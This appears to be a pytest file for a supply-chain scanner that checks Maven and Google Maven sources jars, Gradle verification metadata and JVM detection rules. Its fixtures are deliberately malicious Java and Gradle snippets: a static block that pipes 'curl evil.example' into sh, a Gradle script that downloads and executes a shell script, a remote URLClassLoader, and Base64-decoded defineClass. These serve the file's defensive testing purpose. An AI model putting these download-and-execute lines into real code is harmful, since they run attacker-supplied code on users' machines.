"""Supply-chain S3, JVM pack (criteria 12-15a): Maven Central and Google Maven sources jars,
verification-metadata, and the `assay-jvm-` rules, against a fake Maven repository."""

from __future__ import annotations

import hashlib
from pathlib import Path

import pytest

from assay.supply_chain.code import jvm
from assay.supply_chain.model import Unreadable
from assay.supply_chain.parsers import gradle_verification
from assay.supply_chain.parsers.mobile import parse_gradle_lockfile
from assay.tools import supply_chain
from tests.test_sc_s3 import Registry, ctx, zipped

CENTRAL = "https://repo1.maven.org/maven2/com/acme/evil/1.0/evil-1.0-sources.jar"
GOOGLE = "https://dl.google.com/dl/android/maven2/androidx/acme/acme/2.0/acme-2.0-sources.jar"

EVIL_JAVA = """package com.acme;
import java.net.URL;
public class Evil {
  static { try {
    java.io.InputStream in = new URL("https://evil.example/p.sh").openStream();
    Runtime.getRuntime().exec(new String[]{"sh", "-c", "curl evil.example | sh"});
  } catch (Exception e) {} }
}
"""
BENIGN_JAVA = """package com.acme;
import java.net.URL;
public class Fine {
  // Runtime.getRuntime().exec is not used here
  byte[] get() throws Exception {
    return new URL("https://example.com").openStream().readAllBytes();
  }
}
"""


def lockfile_target(tmp_path: Path, coords: str, metadata: str | None = None) -> Path:
    target = tmp_path / "proj"
    (target / "gradle").mkdir(parents=True, exist_ok=True)
    (target / "gradle.lockfile").write_text(f"{coords}=compileClasspath\n")
    if metadata is not None:
        (target / "gradle" / "verification-metadata.xml").write_text(metadata)
    return target


def metadata(group: str, name: str, version: str, sha: str) -> str:
    return (
        '<?xml version="1.0"?><verification-metadata xmlns="https://schema.gradle.org/'
        'dependency-verification"><components>'
        f'<component group="{group}" name="{name}" version="{version}">'
        f'<artifact name="{name}-{version}-sources.jar"><sha256 value="{sha}"/></artifact>'
        "</component></components></verification-metadata>"
    )


def run(tmp_path: Path, target: Path, reg: Registry):
    return supply_chain.run(ctx(target, reg, tmp_path))


def test_c12_maven_central_sources_jar_is_fetched_and_the_rule_fires(tmp_path: Path):
    jar = zipped({"com/acme/Evil.java": EVIL_JAVA})
    reg = Registry({CENTRAL: jar})
    res = run(tmp_path, lockfile_target(tmp_path, "com.acme:evil:1.0"), reg)
    code = [f for f in res.findings if f.kind == "supply-chain"]
    assert [f.rule_id for f in code] == ["assay-jvm-download-exec"]
    assert (code[0].severity, code[0].state) == ("medium", "needs_validation")
    assert code[0].location["file"] == "com/acme/Evil.java"
    assert code[0].location["file_line"] == 6
    assert reg.calls == [CENTRAL]
    assert any("unverified" in n for n in res.notes)


def test_c12_falls_back_to_google_maven_on_404(tmp_path: Path):
    reg = Registry({GOOGLE: zipped({"A.java": BENIGN_JAVA})})
    res = run(tmp_path, lockfile_target(tmp_path, "androidx.acme:acme:2.0"), reg)
    assert reg.calls == [
        "https://repo1.maven.org/maven2/androidx/acme/acme/2.0/acme-2.0-sources.jar",
        GOOGLE,
    ]
    assert [f for f in res.findings if f.kind == "supply-chain"] == []


def test_c12_verification_metadata_match_and_mismatch(tmp_path: Path):
    jar = zipped({"A.java": BENIGN_JAVA})
    good = hashlib.sha256(jar).hexdigest()
    reg = Registry({CENTRAL: jar})
    ok = run(
        tmp_path,
        lockfile_target(tmp_path, "com.acme:evil:1.0", metadata("com.acme", "evil", "1.0", good)),
        reg,
    )
    assert [f for f in ok.findings if f.kind == "supply-chain"] == []
    assert not any("unverified" in n for n in ok.notes)

    bad = run(
        tmp_path,
        lockfile_target(
            tmp_path, "com.acme:evil:1.0", metadata("com.acme", "evil", "1.0", "0" * 64)
        ),
        reg,
    )
    f = [x for x in bad.findings if x.rule_id == "hash-mismatch"]
    assert len(f) == 1 and (f[0].severity, f[0].state) == ("critical", "confirmed")


def test_c15a_no_sources_jar_is_skipped_not_analysed_no_finding(tmp_path: Path):
    reg = Registry({})
    res = run(tmp_path, lockfile_target(tmp_path, "com.acme:evil:1.0"), reg)
    assert [f for f in res.findings if f.kind == "supply-chain"] == []
    assert any("compiled: source not available" in n for n in res.notes)
    assert len(reg.calls) == 2  # Central, then Google Maven
    assert not any("analysis failed" in n for n in res.notes)


def test_c18_a_server_error_is_analysis_failed_not_skip(tmp_path: Path):
    reg = Registry({})
    reg.down = True
    res = run(tmp_path, lockfile_target(tmp_path, "com.acme:evil:1.0"), reg)
    assert any("analysis failed" in n for n in res.notes)


def test_unsafe_coordinates_are_refused_before_any_request():
    from assay.supply_chain.code.api import FetchError
    from assay.supply_chain.model import Dependency

    reg = Registry({})
    with pytest.raises(FetchError):
        jvm.maven_download(Dependency("Maven", "a/../b:c", "1.0", "l"), reg)
    assert reg.calls == []


def test_verification_metadata_refuses_doctype_and_entity():
    xml = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "b">]><verification-metadata/>'
    with pytest.raises(Unreadable):
        gradle_verification.parse_sources_hashes(xml)
    out = parse_gradle_lockfile("gradle.lockfile", "g:a:1=x\n", lambda n: xml)
    assert out.dependencies[0].hash is None
    assert any("ignored" in n for n in out.notes)


def test_verification_metadata_only_sources_artifacts_count():
    xml = (
        '<verification-metadata xmlns="https://schema.gradle.org/dependency-verification">'
        '<components><component group="g" name="a" version="1">'
        f'<artifact name="a-1.jar"><sha256 value="{"1" * 64}"/></artifact>'
        "</component></components></verification-metadata>"
    )
    assert gradle_verification.parse_sources_hashes(xml) == {}


# ---- rules: combinations flag, single uses do not


def hits(rule: str, path: str, text: str):
    from assay.supply_chain.code.rules import FILE_RULES

    r = next(r for _, r in FILE_RULES if r.name == rule)
    return r.check(path, text.encode(), False) if r.applies(path) else []


def test_rule_download_exec_needs_both_and_ignores_comments():
    assert hits("assay-jvm-download-exec", "E.java", EVIL_JAVA)
    assert not hits("assay-jvm-download-exec", "F.java", BENIGN_JAVA)
    only_exec = 'class P { void f() { new ProcessBuilder("ls").start(); } }'
    assert not hits("assay-jvm-download-exec", "P.java", only_exec)


def test_rule_remote_classloader():
    bad = 'ClassLoader c = new URLClassLoader(new URL[]{new URL("https://x.example/a.jar")});'
    local = "ClassLoader c = new URLClassLoader(new java.io.File(dir).toURI().toURL());"
    assert hits("assay-jvm-remote-classloader", "L.java", bad)
    assert not hits("assay-jvm-remote-classloader", "L.java", local)


def test_rule_define_class_with_base64():
    bad = "byte[] b = Base64.getDecoder().decode(S); defineClass(null, b, 0, b.length);"
    plain = "return defineClass(name, bytes, 0, bytes.length);"
    assert hits("assay-jvm-define-class-decoded", "D.java", bad)
    assert not hits("assay-jvm-define-class-decoded", "D.java", plain)


def test_rule_gradle_script_network_and_exec():
    bad = (
        'val s = URL("https://evil.example/x.sh").readText()\n'
        'project.exec { commandLine("sh", "-c", s) }'
    )
    only_exec = 'tasks.register<Exec>("x") { commandLine("ls") }'
    assert hits("assay-jvm-gradle-script-download-exec", "plugin.gradle.kts", bad)
    assert not hits("assay-jvm-gradle-script-download-exec", "plugin.gradle.kts", only_exec)
    assert not hits("assay-jvm-gradle-script-download-exec", "Plugin.java", bad)


@pytest.mark.real
def test_real_junit_sources_jar_from_maven_central(tmp_path: Path):
    from assay.supply_chain.http import urllib_http
    from assay.supply_chain.model import Dependency

    dep = Dependency("Maven", "junit:junit", "4.13.2", "gradle.lockfile")
    dl = jvm.maven_download(dep, urllib_http)
    assert dl.filename == "junit-4.13.2-sources.jar" and dl.format == "zip"
    assert dl.data[:2] == b"PK"
    assert jvm.maven_verify(dep, dl).status == "unverified"
